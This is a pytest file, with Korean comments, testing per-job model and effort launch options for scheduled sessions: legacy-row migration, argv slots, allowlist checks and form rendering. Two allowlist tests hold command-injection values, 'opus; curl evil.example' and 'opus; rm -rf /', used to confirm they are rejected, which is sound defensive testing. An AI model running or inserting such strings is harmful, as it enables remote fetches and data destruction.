"""잡별 세션 모델·effort(이슈 #477 Task 3).

재는 것 셋:
1. **옛 행이 그대로 돈다** — 칸이 없던 시절의 `batch_job` 행이 마이그레이션
   뒤 `model=''`·`effort=''` 이고, 그 잡의 발사 argv 가 오늘과 바이트 동일하다
   (두 슬롯 다 `-`). 이 성질이 깨지면 아무도 아무것도 안 골랐는데 매일 아침
   도는 잡의 모델이 바뀐다.
2. **고른 값이 ssh 경계까지 간다** — 화면 저장 → DB → `_launch` →
   `dispatch.run_claude` → `claude_run.build_argv` 의 실제 argv 슬롯.
3. **허용목록 밖은 거절이다** — 화면(저장)과 발사(DB 에 이미 들어와 있는 값)
   두 곳 모두. 이 문자열은 원격 셸 인자가 되고, model 은 `build_argv` 에
   검증이 아예 없어 그 두 자리가 유일한 그물이다.
"""
import os
import re
import sqlite3
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import pytest

import batch
import claude_run
import defaults
import tracker
import helpers
from helpers import _REAL_RUN_CLAUDE
from helpers import LiveConsole, mark_catalog_registered

THU = "2026-08-20T08:31:00"      # 목요일 08:31

# 칸이 생기기 **전**의 `batch_job` DDL. `tracker.SCHEMA` 의 CREATE TABLE 과
# 같은 모양이다(model·effort·catalog_key 는 전부 ALTER 로 붙는 칸이라 여기
# 없다) — 옛 운영 DB 를 그대로 흉내 낸다.
_LEGACY_DDL = """
CREATE TABLE batch_job (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  key TEXT NOT NULL UNIQUE,
  name TEXT NOT NULL,
  dow TEXT NOT NULL DEFAULT '*',
  at TEXT NOT NULL DEFAULT '09:00',
  action TEXT NOT NULL DEFAULT 'session',
  payload TEXT NOT NULL DEFAULT '',
  enabled INTEGER NOT NULL DEFAULT 1,
  last_run TEXT,
  last_status TEXT NOT NULL DEFAULT '',
  created TEXT NOT NULL, updated TEXT NOT NULL);
"""


def _legacy_db(path):
    """칸이 없던 시절의 DB 를 만들고 잡 한 행을 심는다."""
    con = sqlite3.connect(path)
    con.executescript(_LEGACY_DDL)
    con.execute(
        "INSERT INTO batch_job(key,name,dow,at,action,payload,enabled,"
        "last_status,created,updated) "
        "VALUES(?,?,'0,1,2,3,4','09:00','session','p',1,'',?,?)",
        ("weekly-report", "주간 업무 보고 작성", "2026-08-21T08:50:00",
         "2026-08-21T08:50:00"))
    con.commit()
    con.close()


def tracker_scheds(jid):
    conn = tracker.connect()
    try:
        return tracker.batch_schedules(conn, jid)
    finally:
        conn.close()


@pytest.fixture
def db(tmp_path, monkeypatch):
    monkeypatch.setattr(tracker, "DB_PATH", str(tmp_path / "t.db"))
    return str(tmp_path / "t.db")


def _job_row(key="weekly-report", catalog_key="cut-gate-effect", name="주간보고",
             model="", effort=""):
    conn = tracker.connect()
    try:
        jid = tracker.batch_job_create(conn, key, catalog_key, name)
        tracker.batch_sched_add(conn, jid, "0,1,2,3,4", "09:00")
        if model or effort:
            tracker.batch_job_set_launch_opts(conn, jid, model, effort)
        mark_catalog_registered(conn)
        tracker.setting_set(conn, batch.SEED_MARKER_KEY, "1")
        return jid, tracker.batch_job(conn, jid)
    finally:
        conn.close()


# ── 1. 마이그레이션 — 옛 행이 손실 없이 온다 ─────────────────────────────

def test_old_rows_get_the_columns_with_empty_values(db):
    _legacy_db(db)
    conn = tracker.connect()                    # 여기서 _migrate 가 돈다
    try:
        cols = {r["name"]
                for r in conn.execute("PRAGMA table_info(batch_job)")}
        assert {"model", "effort"} <= cols, "칸이 안 붙었다"
        job = tracker.batch_jobs(conn)[0]
        assert job["model"] == "" and job["effort"] == ""
        assert job["key"] == "weekly-report"
        assert job["name"] == "주간 업무 보고 작성"
    finally:
        conn.close()


def test_migration_is_idempotent(db):
    """`_migrate` 는 접속마다 돈다 — 두 번째 접속이 `duplicate column` 으로
    죽으면 배포 직후 콘솔이 통째로 못 뜬다."""
    _legacy_db(db)
    for _ in range(3):
        conn = tracker.connect()
        job = tracker.batch_jobs(conn)[0]
        conn.close()
    assert (job["model"], job["effort"]) == ("", "")


def test_unset_is_no_flag_not_the_settings_default(db):
    """빈 값은 `/settings` 의 `launch.model`(공장값 opus)로 떨어지지 **않는다**.

    발사 카드와 어휘가 다른 지점이고, 여기가 갈리면 아무도 아무것도 안
    골랐는데 도는 잡의 모델이 조용히 바뀐다."""
    conn = tracker.connect()
    assert defaults.get(conn, "launch.model") == "opus"   # 전제
    conn.close()
    assert batch.job_launch_opts(
        {"model": "", "effort": ""}) == (None, None, "")


# ── 2. 고른 값이 ssh argv 까지 간다 ──────────────────────────────────────

def _argv_of_launch(monkeypatch, job, sched=None):
    """`_launch` 를 태우고 **진짜 `build_argv` 가 만든 argv** 를 돌려준다.

    conftest 의 전역 스텁(`dispatch.run_claude`)을 진짜 함수로 되돌리되
    `dispatch.subprocess.run` 을 막는다 — 스텁의 kwargs 만 재면 `run_claude`
    가 그 값을 build_argv 로 정말 넘기는지는 한 줄도 안 재진다."""
    seen = {}

    class _P:
        returncode = 0
        stdout = "backgrounded · deadbeef · batch"
        stderr = ""

    def _fake_run(argv, **kw):
        seen["argv"] = argv
        return _P()

    monkeypatch.setattr(batch.dispatch, "run_claude", _REAL_RUN_CLAUDE)
    monkeypatch.setattr(batch.dispatch.subprocess, "run", _fake_run)
    sched = sched or {"id": 1, "job_id": job["id"], "dow": "*", "at": "09:00",
                      "enabled": 1, "last_run": None}
    ok, detail, consume = batch._launch(job, sched)
    return ok, detail, seen["argv"]


def test_a_job_with_no_options_launches_exactly_like_today(db, monkeypatch):
    _jid, job = _job_row()
    ok, detail, argv = _argv_of_launch(monkeypatch, job)
    assert ok is True
    # argv = SSH + [wrapper, label, b64prompt, cwd, model, mode, b64display,
    #               effort, perms, resume] — model·effort 슬롯이 '-' 여야 플래그가
    # 없다. resume 슬롯이 끝에 추가되면서(이슈 #746 P23) 모든 자리가 한 칸씩
    # 밀렸다 — model -5→-6, effort -2→-3, perms -1→-2, 그 뒤에 resume -1(기본 "-")
    # 이 새로 생겼다. 옛 자리를 그대로 두면 이 그물이 우연히 다른 슬롯(mode·resume)
    # 을 재면서도 계속 초록일 뻔했다(2026-09-24 재리뷰 I1 실측 — 실제로는 빨강이었다).
    assert argv[-6] == "-", f"model 슬롯이 '-' 가 아니다: {argv}"
    assert argv[-3] == "-", f"effort 슬롯이 '-' 가 아니다: {argv}"
    assert argv[-2] == "skip"                   # 무인 발사 계약은 그대로
    assert argv[-1] == "-"                      # resume 기본(이어 띄우기 아님)
    assert detail == "세션 deadbeef 발사", "옵션이 없으면 이력 줄도 종전 그대로"


def test_a_job_with_options_puts_them_in_the_ssh_argv(db, monkeypatch):
    _jid, job = _job_row(model="sonnet", effort="high")
    ok, detail, argv = _argv_of_launch(monkeypatch, job)
    assert ok is True
    # resume 슬롯 추가로 한 칸씩 밀렸다(이슈 #746 P23) — 위 테스트와 같은 이유.
    assert argv[-6] == "sonnet", f"model 이 안 실렸다: {argv}"
    assert argv[-3] == "high", f"effort 가 안 실렸다: {argv}"


def test_the_launch_detail_still_reads_as_an_owned_batch_session(db,
                                                                 monkeypatch):
    """옵션 줄을 **같은 줄에** 붙이면 `tracker._LAUNCH_DETAIL_RE`(줄 전체
    앵커)가 안 맞아 `owned_bg_ids` 가 배치 세션을 못 알아본다 — 자동 정리가
    조용히 멈추는 경로다."""
    _jid, job = _job_row(model="sonnet", effort="high")
    ok, detail, _argv = _argv_of_launch(monkeypatch, job)
    assert ok is True
    assert "model sonnet" in detail and "effort high" in detail, \
        "이력에 무엇으로 떴는지가 안 남는다"
    assert tracker.launch_bg_id(detail) == "deadbeef", \
        f"발사 요약 파서가 깨졌다: {detail!r}"
    assert tracker.launch_bg_id("[수동] " + detail) == "deadbeef"


def test_run_one_carries_the_options_through_the_manual_button(db,
                                                               monkeypatch):
    """「지금 실행」도 같은 값으로 떠야 한다 — `_launch` 만 재면 화면 버튼이
    잡 행을 다시 안 읽고 발사하는 경로를 못 본다."""
    jid, _job = _job_row(model="fable", effort="low")
    calls = []
    out = ("l", 0, "backgrounded · deadbeef · x")
    monkeypatch.setattr(batch.dispatch, "run_claude",
                        lambda *a, **kw: (calls.append(kw), out)[1])
    ok, _detail = batch.run_one(jid, manual=True, now=THU)
    assert ok is True and calls
    assert calls[0]["model"] == "fable" and calls[0]["effort"] == "low"


# ── 3. 허용목록 밖은 거절 ────────────────────────────────────────────────

def test_launch_refuses_a_value_that_is_not_on_the_allowlist(db, monkeypatch):
    """DB 에 이미 들어와 있는 값(손 편집·옛 코드)도 믿지 않는다.

    2026-09-12 까지 **model 은 `build_argv` 에 검증이 아예 없어** 여기가
    유일한 그물이었다. 지금은 `claude_run.MODELS` 가 뒤에 한 겹 더 선다 —
    그렇다고 이 그물을 지우지 마라: 뒷겹은 ValueError 라 발사 경로가
    500 으로 죽고, 여기서 접어야 화면이 사유를 말한다."""
    jid, _job = _job_row()
    conn = tracker.connect()
    conn.execute("UPDATE batch_job SET model=? WHERE id=?",
                 ("opus; curl evil.example", jid))
    conn.commit()
    job = tracker.batch_job(conn, jid)
    conn.close()

    calls = []
    monkeypatch.setattr(batch.dispatch, "run_claude",
                        lambda *a, **kw: (calls.append(kw), ("l", 0, ""))[1])
    ok, detail, consume = batch._launch(
        job, {"id": 1, "dow": "*", "at": "09:00", "enabled": 1,
              "last_run": None})
    assert ok is False and consume is False
    assert "허용 목록 밖" in detail
    assert calls == [], "거절했는데 발사가 나갔다"


def test_build_argv_still_rejects_an_effort_outside_the_levels():
    """화면·발사 앞단을 고쳤다고 `claude_run` 의 마지막 그물을 지우지 않는다."""
    with pytest.raises(ValueError):
        claude_run.build_argv("p", 1, effort="turbo")


def test_saving_an_out_of_list_value_writes_nothing(db, monkeypatch):
    jid, _job = _job_row()
    form = {"token": ["t"], "sid": [], "new_at": [""],
            "model": ["opus; rm -rf /"], "effort": [""]}
    conn = tracker.connect()
    sid = tracker.batch_schedules(conn, jid)[0]["id"]
    conn.close()
    form["sid"] = [str(sid)]
    form["preset_%d" % sid] = ["weekday"]
    form["at_%d" % sid] = ["10:00"]

    code, body, loc = batch.handle_schedules(jid, form, now=THU)

    assert code == 200 and loc == ""
    assert "허용 목록 밖" in body
    conn = tracker.connect()
    job = tracker.batch_job(conn, jid)
    scheds = tracker.batch_schedules(conn, jid)
    conn.close()
    assert job["model"] == "", "거절했는데 값이 들어갔다"
    assert scheds[0]["at"] == "09:00", \
        "옵션 거절이 스케줄만 절반 바꿔 놓으면 안 된다"


# ── 화면 — 세션 잡에만 칸이 뜬다 ─────────────────────────────────────────

def _form_html(html, jid):
    """그 잡의 저장 폼만 떼어 온다. **화면 제목 글자로 위치를 잡지 않는다** —
    콘솔 껍데기에 같은 글자가 이미 있다(#477 Task 1 에서 밟은 함정)."""
    anchor = f'action="/batch/{jid}/schedules"'
    i = html.index(anchor)
    return html[i:html.index("</form>", i)]


def test_session_job_card_offers_the_selects(db):
    jid, job = _job_row(model="opus", effort="max")
    html = batch._job_card("t", job, tracker_scheds(jid), [], THU)
    form = _form_html(html, jid)
    assert 'name="model"' in form and 'name="effort"' in form
    assert '<option value="opus" selected>' in form
    assert '<option value="max" selected>' in form
    for m in defaults.SESSION_MODELS:
        if m != "-":
            assert f'value="{m}"' in form, m
    for e in claude_run.EFFORT_LEVELS:
        assert f'value="{e}"' in form, e


def test_command_job_card_has_no_selects(db):
    """`action == "command"` 인 잡은 세션을 안 띄운다 — 칸을 내면 화면이
    거짓말을 한다(고른 모델로 뜨는 것이 없다)."""
    jid, job = _job_row(key="triage", catalog_key="issue-triage",
                        name="이슈 분류")
    assert batch.CATALOG["issue-triage"]["action"] == "command"   # 전제
    html = batch._job_card("t", job, tracker_scheds(jid), [], THU)
    form = _form_html(html, jid)
    assert 'name="model"' not in form and 'name="effort"' not in form


def test_a_command_job_ignores_a_hand_posted_option(db):
    jid, _job = _job_row(key="triage", catalog_key="issue-triage",
                         name="이슈 분류")
    assert batch.CATALOG["issue-triage"]["action"] == "command"   # 전제
    conn = tracker.connect()
    sid = tracker.batch_schedules(conn, jid)[0]["id"]
    conn.close()
    form = {"token": ["t"], "sid": [str(sid)], "preset_%d" % sid: ["weekday"],
            "at_%d" % sid: ["09:00"], "new_at": [""], "model": ["opus"],
            "effort": ["max"]}

    code, _body, loc = batch.handle_schedules(jid, form, now=THU)

    assert code == 200 and loc.startswith("/batch?saved=")
    conn = tracker.connect()
    job = tracker.batch_job(conn, jid)
    conn.close()
    assert (job["model"], job["effort"]) == ("", ""), \
        "세션을 안 띄우는 잡에 발사 옵션이 저장됐다"


def test_render_page_shows_the_select_for_a_session_job_only(db):
    """화면 전체 렌더 — 카드 함수만 재면 `render_page` 배선을 한 줄도 안 잰다."""
    sjid, _s = _job_row(key="wr", catalog_key="cut-gate-effect", name="주간보고")
    cjid, _c = _job_row(key="triage", catalog_key="issue-triage",
                        name="이슈 분류")
    assert batch.CATALOG["issue-triage"]["action"] == "command"   # 전제
    conn = tracker.connect()
    tracker.batch_job_set_launch_opts(conn, sjid, "sonnet", "xhigh")
    conn.close()

    html = batch.render_page("t", now=THU)

    sform = _form_html(html, sjid)
    cform = _form_html(html, cjid)
    assert 'name="model"' in sform
    assert '<option value="sonnet" selected>' in sform
    assert 'name="effort"' in sform
    assert '<option value="xhigh" selected>' in sform
    assert 'name="model"' not in cform and 'name="effort"' not in cform
    # 접기 밖 요약 줄에도 뜬다 — 무엇으로 뜨는지가 접힌 채면 안 보인다.
    assert "model sonnet · effort xhigh" in html


def test_saving_through_the_live_route_persists_the_options(db, monkeypatch):
    """라우트를 **지나가며** 잰다 — 핸들러 직접 호출은 `console.do_POST` 의
    폼 전달을 한 줄도 안 지난다(`LiveConsole` 머리말)."""
    jid, _job = _job_row()
    conn = tracker.connect()
    sid = tracker.batch_schedules(conn, jid)[0]["id"]
    conn.close()
    import console
    monkeypatch.setattr(console, "_read_token", lambda: "tok")
    fields = {"sid": [str(sid)], "preset_%d" % sid: ["weekday"],
              "at_%d" % sid: ["09:00"], "new_at": [""], "model": ["sonnet"],
              "effort": ["high"]}
    with LiveConsole() as c:
        code, loc, _body = c.post(f"/batch/{jid}/schedules", fields,
                                  token="tok")

    assert code == 302 and loc == f"/batch?saved={jid}"
    conn = tracker.connect()
    job = tracker.batch_job(conn, jid)
    conn.close()
    assert (job["model"], job["effort"]) == ("sonnet", "high")


def test_a_submit_without_the_fields_does_not_wipe_the_options(db):
    """칸이 안 실린 제출(칸이 생기기 전에 열어 둔 탭)이 저장 버튼 한 번으로
    남의 설정을 지우면 안 된다."""
    jid, _job = _job_row(model="opus", effort="max")
    conn = tracker.connect()
    sid = tracker.batch_schedules(conn, jid)[0]["id"]
    conn.close()
    form = {"token": ["t"], "sid": [str(sid)], "preset_%d" % sid: ["weekday"],
            "at_%d" % sid: ["09:00"], "new_at": [""]}

    code, _body, loc = batch.handle_schedules(jid, form, now=THU)

    assert code == 200 and loc.startswith("/batch?saved=")
    conn = tracker.connect()
    job = tracker.batch_job(conn, jid)
    conn.close()
    assert (job["model"], job["effort"]) == ("opus", "max")


# ── 목록의 정본 ──────────────────────────────────────────────────────────

def test_the_option_lists_are_derived_not_copied():
    """목록을 복제하면 select 가 여는 값과 ssh 경계 검증이 갈린다."""
    assert [v for v, _t in batch.job_model_options()] == ["", *claude_run.MODELS]
    assert [v for v, _t in batch.job_effort_options()] == ["", *claude_run.EFFORT_LEVELS]
    assert set(claude_run.MODELS) == set(defaults.SESSION_MODELS) - {"-"}
    # 소스에 값을 손으로 적어 두지 않았다 — 목록이 파생인지 눈이 아니라
    # 글자로 못 박는다.
    src = open(os.path.join(os.path.dirname(os.path.dirname(
        os.path.abspath(__file__))), "batch.py"), encoding="utf-8").read()
    body = src[src.index("JOB_UNSET = "):src.index("def job_launch_opts")]
    for value in ("opus", "sonnet", "fable", "xhigh", "medium"):
        assert not re.search(rf'"{value}"', body), \
            f"발사 옵션 목록에 {value} 가 리터럴로 박혔다 — 정본에서 파생시켜라"


# ── 다른 구동기의 모델(이슈 #20644) ──────────────────────────────────────

def _save(jid, model, effort, at="09:00"):
    conn = tracker.connect()
    sid = tracker.batch_schedules(conn, jid)[0]["id"]
    conn.close()
    form = {"token": ["t"], "sid": [str(sid)], f"preset_{sid}": ["weekday"], f"at_{sid}": [at], "new_at": [""],
            "opts_shown": ["1"], "model": [model], "effort": [effort]}
    got = batch.handle_schedules(jid, form, now=THU)
    conn = tracker.connect()
    try:
        return got, tracker.batch_job(conn, jid)
    finally:
        conn.close()


def test_a_job_keeps_and_launches_an_api_model(db, monkeypatch, tmp_path):
    import driver
    helpers.fake_driver(monkeypatch, tmp_path)
    conn = tracker.connect()
    defaults.put(conn, "driver.on", "both")
    conn.close()
    jid, _job = _job_row()
    (code, _body, loc), job = _save(jid, "fake-big", "high")
    assert code == 200 and loc.startswith("/batch?saved=")
    assert batch.job_launch_opts(job) == ("fake-big", "high", "")
    form = _form_html(batch._job_card("t", job, tracker_scheds(jid), [], THU), jid)
    assert '<option value="fake-big" selected>fake-big</option>' in form and 'value="fake-small"' in form

    (_code, body, loc), kept = _save(jid, "gpt", "high")
    assert loc == "" and "허용 목록 밖" in body and kept["model"] == "fake-big"

    # 플러그인이 내려가면 값은 남고, 띄우면 사유를 내며, 칸은 그 값으로 선다
    monkeypatch.setattr(driver, "_TABLE", {})
    model, effort, why = batch.job_launch_opts(job)
    assert (model, effort) == (None, None) and "허용 목록 밖 모델" in why
    for html in (batch._opts_rows(job), batch._mq_opts(job)):
        assert '<option value="fake-big" selected>fake-big (지금 못 쓰는 모델)</option>' in html
    # 안 고친 값은 막지 않는다 — 시각만 고치는 저장이 선다. 다른 못 쓰는 값은 여전히 거절이다
    (code, _body, loc), moved = _save(jid, "fake-big", "high", at="10:30")
    assert code == 200 and loc.startswith("/batch?saved="), _body
    assert moved["model"] == "fake-big" and tracker_scheds(jid)[0]["at"] == "10:30"
    (_code, body, loc), _kept = _save(jid, "fake-small", "high")
    assert loc == "" and "허용 목록 밖" in body


def test_session_job_selects_pair_and_the_screen_carries_the_table_once(db):
    """이슈 #20644 — 잡마다 폼이 따로라 짝 열쇠는 같아도 된다."""
    jid, job = _job_row(model="opus", effort="max")
    for html in (_form_html(batch._job_card("t", job, tracker_scheds(jid), [], THU), jid), batch._mq_opts(job)):
        assert 'data-mp-model="job" data-mp-use="session"' in html
        assert 'data-mp-effort="job" data-mp-use="session"' in html
    assert batch.render_page("t", now=THU).count('id="wd-models"') == 1


def _on_api(monkeypatch, tmp_path):
    helpers.fake_driver(monkeypatch, tmp_path)
    conn = tracker.connect()
    defaults.put(conn, "driver.on", "api")
    conn.close()


def _shown_opts(job):
    """펼친 칸 두 벌(배치 타일, 설정 카드 착지 행)의 세션 옵션 글."""
    st = {"kind": "", "slot": "", "bad": None, "good": None, "why": ""}
    return batch._values_html(job, tracker_scheds(job["id"]), THU, st, {}), batch._mq_vals(job, [], st, {})


def test_job_value_line_says_what_will_run(db, monkeypatch, tmp_path):
    """저장값이 그대로 도는 것처럼 적지 않는다 — 켠 구동기가 바꾸면 실제 값과 고른 값을 함께 말한다(이슈 #20644)."""
    _jid, job = _job_row(model="opus", effort="max")
    for html in _shown_opts(job):
        assert "model opus · effort max" in html and "고른 값" not in html      # Claude 만 쓰는 관제소는 종전 글
    _on_api(monkeypatch, tmp_path)
    for html in _shown_opts(job):
        assert "model fake-small · effort low (고른 값 model opus · effort max)" in html
    _jid, blank = _job_row(key="blank")
    for html in _shown_opts(blank):
        assert "model fake-small" in html and "고른 값" not in html             # 빈 칸을 구동기가 채운 것은 바꾼 것이 아니다


def test_a_job_value_equal_to_the_launch_default_still_says_it_was_swapped(db, monkeypatch, tmp_path):
    """잡 칸의 값은 사람이 고른 것이다 — 세션 발사 기본과 같아도 바꿔 띄웠으면 이력에 남는다(이슈 #20644)."""
    _on_api(monkeypatch, tmp_path)
    _jid, job = _job_row(model="opus")
    assert job["model"] == defaults.spec("launch.model").default
    monkeypatch.setattr(batch.dispatch, "run_claude", _REAL_RUN_CLAUDE)
    ok, detail, _burn = batch._launch(job, {"id": 1, "job_id": job["id"], "dow": "*", "at": "09:00", "enabled": 1, "last_run": None})
    assert ok is True, detail
    assert "(고른 값 opus)" in detail, detail

